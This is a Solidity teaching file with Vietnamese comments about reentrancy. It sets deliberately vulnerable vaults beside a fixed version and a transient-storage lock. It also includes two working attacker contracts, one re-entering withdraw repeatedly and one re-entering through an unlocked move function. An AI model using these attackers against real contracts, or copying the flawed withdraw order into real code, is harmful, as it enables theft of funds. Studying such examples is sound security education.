// SPDX-License-Identifier: MIT
pragma solidity ^0.9.0;

// CÁC HỢP ĐỒNG TRONG TỆP NÀY CỐ Ý CÓ LỖI ĐỂ HỌC. KHÔNG TRIỂN KHAI LÊN MẠNG THẬT.

interface IQuy {
    function deposit() external payable;
    function withdraw() external;
}

/// LỖI: gửi ETH trước khi xóa số dư.
contract QuyLoi {
    mapping(address => uint256) public balanceOf;
    uint256 public total;

    error SendFailed();

    function deposit() external payable {
        balanceOf[msg.sender] += msg.value;
        total += msg.value;
    }

    function withdraw() external virtual {
        uint256 v = balanceOf[msg.sender];
        (bool ok, ) = msg.sender.call{value: v}(""); // gọi ra ngoài
        if (!ok) revert SendFailed();
        balanceOf[msg.sender] = 0; // cập nhật quá muộn
        unchecked { total -= v; }
    }
}

/// Sửa bằng thứ tự kiểm tra, cập nhật, gọi ngoài.
contract QuyThuTu {
    mapping(address => uint256) public balanceOf;
    uint256 public total;

    error SendFailed();

    function deposit() external payable {
        balanceOf[msg.sender] += msg.value;
        total += msg.value;
    }

    function withdraw() external {
        uint256 v = balanceOf[msg.sender];
        balanceOf[msg.sender] = 0;
        total -= v;
        (bool ok, ) = msg.sender.call{value: v}("");
        if (!ok) revert SendFailed();
    }
}

/// Khóa chống tái nhập đặt ở lưu trữ tạm, dùng chung cho mọi hàm có modifier.
abstract contract KhoaTaiNhap {
    bool transient locked;

    error Reentrancy();

    modifier nonReentrant() {
        if (locked) revert Reentrancy();
        locked = true;
        _;
        locked = false;
    }
}

/// Giữ thứ tự sai nhưng có khóa ở withdraw; hàm move thiếu khóa nên vẫn có lỗi.
contract QuyKhoaThieu is KhoaTaiNhap {
    mapping(address => uint256) public balanceOf;
    uint256 public total;

    error SendFailed();

    function deposit() external payable {
        balanceOf[msg.sender] += msg.value;
        total += msg.value;
    }

    function move(address to, uint256 v) external { // LỖI: thiếu nonReentrant
        balanceOf[msg.sender] -= v;
        balanceOf[to] += v;
    }

    function withdraw() external nonReentrant {
        uint256 v = balanceOf[msg.sender];
        (bool ok, ) = msg.sender.call{value: v}("");
        if (!ok) revert SendFailed();
        balanceOf[msg.sender] = 0;
        unchecked { total -= v; }
    }
}

/// Bên tấn công: gọi lại withdraw mỗi khi nhận ETH, tối đa n lần.
contract TaiNhap {
    IQuy immutable quy;
    uint256 left;

    constructor(IQuy q) { quy = q; }

    function attack(uint256 n) external payable {
        left = n;
        quy.deposit{value: msg.value}();
        quy.withdraw();
    }

    receive() external payable {
        if (left > 0) {
            left--;
            quy.withdraw();
        }
    }
}

/// Bên tấn công tái nhập qua hàm khác: trong lúc nhận ETH, chuyển số dư cho đồng phạm.
contract TaiNhapCheo {
    QuyKhoaThieu immutable quy;
    address immutable friend;

    constructor(QuyKhoaThieu q, address f) { quy = q; friend = f; }

    function attack() external payable {
        quy.deposit{value: msg.value}();
        quy.withdraw();
    }

    receive() external payable {
        quy.move(friend, quy.balanceOf(address(this)));
    }
}
